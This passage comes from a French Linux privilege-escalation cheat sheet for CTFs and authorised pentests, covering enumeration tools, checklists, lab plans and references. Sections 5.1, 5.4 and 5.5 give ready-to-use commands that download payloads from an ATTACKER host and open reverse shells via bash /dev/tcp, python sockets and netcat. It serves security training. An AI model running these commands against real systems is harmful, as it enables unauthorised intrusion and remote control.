| **unix-privesc-check** | Check standard | `./unix-privesc-check standard` |
| **sudo_killer** | Audit règles sudo/CVEs | `./sudo_killer.sh` |

**Bon usage linpeas :**
```bash
# Sur l'attaquant
python3 -m http.server 8000
# Sur la cible
wget http://ATTACKER:8000/linpeas.sh -O /tmp/lp.sh
chmod +x /tmp/lp.sh
/tmp/lp.sh | tee /tmp/linpeas.out
# Lire les sections rouges/jaunes en priorité, mais vérifier manuellement
```

### 5.2 Monitoring / process

| Outil | Pourquoi |
|---|---|
| `pspy` | voit les commandes lancées par root/cron (même invisibles dans crontab) |
| `procmon.sh` (simple loop) | fallback si pas de pspy |
| `strace`/`ltrace` | comprendre un binaire SUID custom |

Fallback sans pspy :
```bash
# snapshot des process
while true; do ps -eo user,command --no-headers 2>/dev/null | sort -u; sleep 1; done
```

### 5.3 Exploitation / aide

| Outil | Usage |
|---|---|
| **GTFOBins** | référence sudo/SUID/capabilities/file read-write |
| **searchsploit / exploit-db** | trouver exploits locaux par version |
| **linux-exploit-suggester.sh / les2** | suggérer CVE kernel (à vérifier, beaucoup de faux positifs) |
| **nmap --interactive / --script** (legacy) | uniquement vieux contextes |
| **gcc / musl-gcc** | compiler exploits sur place ou statiquement |

```bash
# searchsploit
searchsploit "linux kernel 4.4 ubuntu privilege escalation"
searchsploit -m linux/local/45010.c

# linux-exploit-suggester
./linux-exploit-suggester.sh
```

### 5.4 Transfert de fichiers

```bash
# Attaquant
python3 -m http.server 8000
# Cible
wget http://ATTACKER:8000/linpeas.sh -O /tmp/lp.sh
curl http://ATTACKER:8000/linpeas.sh -o /tmp/lp.sh

# Sans wget/curl
busybox wget http://ATTACKER:8000/file -O /tmp/file
python3 -c "import urllib.request; urllib.request.urlretrieve('http://ATTACKER:8000/f','/tmp/f')"

# Base64 (petits fichiers)
# Attaquant: base64 -w0 exploit > exploit.b64
# Cible: echo '<b64>' | base64 -d > /tmp/exploit && chmod +x /tmp/exploit

# Netcat
# Attaquant: nc -lvnp 9001 < linpeas.sh
# Cible: nc ATTACKER 9001 > /tmp/lp.sh
```

### 5.5 Shells & TTY

```bash
# Reverse shell (bash)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Netcat
nc -e /bin/sh ATTACKER_IP 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

# TTY stable
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm
```

---

## 6. Checklist d'énumération (copiable)

```text
[ ] id / groups / sudo -l / sudo -V
[ ] uname -a / os-release / arch
[ ] /etc/passwd / users avec shell / home dirs
[ ] SUID/SGID (find / -perm -4000 ...)
[ ] Capabilities (getcap -r /)
[ ] Cron / timers / systemd (crontab, /etc/cron*, systemctl list-timers)
[ ] Process running as root (ps aux) + pspy
[ ] Services locaux (ss -tunlp)
[ ] Fichiers writable / scripts root exécutés
[ ] PATH writable dirs
[ ] NFS exports (no_root_squash)
[ ] Creds: configs web, .env, backups, history, db files
[ ] SSH keys / authorized_keys / known_hosts
[ ] Docker/lxd/disk/adm groups
[ ] Kernel/CVE only if needed
[ ] Re-check: relire linpeas output, relancer pspy, regarder ce qui tourne toutes les minutes
```

---

## 7. Erreurs classiques (anti-patterns)

- **Lancer linpeas et ne rien lire** : l'outil trouve, toi tu confirmes.
- **Sauter sur un kernel exploit** alors qu'un `sudo vim` était gratuit.
- **Oublier `getcap`** : HTB Cap existe littéralement pour ça.
- **Ne pas vérifier les permissions du script cible** (writable? owner? appelé par root?).
- **Ignorer les ports locaux** : un MySQL root local = souvent game over.
- **Oublier `-p` sur bash SUID** : bash droppe l'euid.
- **Compiler un exploit incompatible** (glibc/arch/kernel). Préférer compiler sur cible ou binaire statique.
- **Ne pas stabiliser le shell** : tu perds ton TTY au premier Ctrl+C.
- **Pas de notes** : tu oublies ce que tu as testé après 30 min.

---

## 8. Lab plan (progression recommandée)

### Niveau 1 — Fondamentaux
- OverTheWire Bandit (permissions, SUID, cron basics)
- THM: Linux Fundamentals + Linux PrivEsc

### Niveau 2 — Misconfigurations classiques
- THM: LinPrivEsc / Kenobi / Skynet
- HTB: Lame, Bashed, Nibbles, Shocker (retired)

### Niveau 3 — Patterns réalistes
- HTB: Cap (capabilities), Knife (sudo GTFOBins), Admirer (PYTHONPATH), Tabby (lxd)
- PG Practice: boxes Linux "easy/intermediate" (sudo, cron, creds, services)

### Niveau 4 — CVE / conditions réelles
- Machines avec PwnKit / DirtyPipe / Baron Samedit (selon lab)
- Audit d'une VM volontairement vulnérable (Metasploitable-like / custom)

### Niveau 5 — Méthode pentest
- Enchaîner foothold web -> enum local -> privesc -> loot -> rapport
- Timer 90 min par box, prise de notes structurée

---

## 9. Mini-template de notes (à copier par box)

```md
## Target
- IP:
- OS/Kernel:
- Users:
- Creds found:

## Enum
- sudo -l:
- SUID:
- Capabilities:
- Cron/timers:
- Local ports:
- Writable interesting:

## Hypothèses
1.
2.

## Exploit path (validé)
- Vecteur:
- Pré-requis:
- Commandes:
- Preuve: `id` / flag

## Loot / cleanup
- 
```

---

## 10. Références (à garder sous la main)

- GTFOBins: https://gtfobins.github.io/
- HackTricks Linux PrivEsc: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- PayloadsAllTheThings Linux PrivEsc: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
- PEASS-ng (linpeas/winpeas): https://github.com/peass-ng/PEASS-ng
- pspy: https://github.com/DominicBreuker/pspy
- linux-exploit-suggester: https://github.com/The-Z-Labs/linux-exploit-suggester
- LES2: https://github.com/jondonas/linux-exploit-suggester-2
- GTFOArgs (complément): https://gtfoargs.github.io/
- LOLBAS (Windows, pour culture): https://lolbas-project.github.io/
- Exploit-DB / searchsploit: https://www.exploit-db.com/
- Qualys PwnKit advisory: https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
- Dirty Pipe: https://dirtypipe.cm4all.com/
- Dirty COW: https://dirtycow.ninja/

---

## 11. Rappel éthique / légal

Ce contenu est destiné à l'apprentissage en environnement autorisé : CTF, labs, machines personnelles, missions avec contrat. Tester ces techniques sur des systèmes sans autorisation explicite est illégal.

---

*Fiche construite pour un usage opérateur: énumérer, comprendre, prouver, documenter.*  
*Dernière mise à jour: 2026-12-17.*  
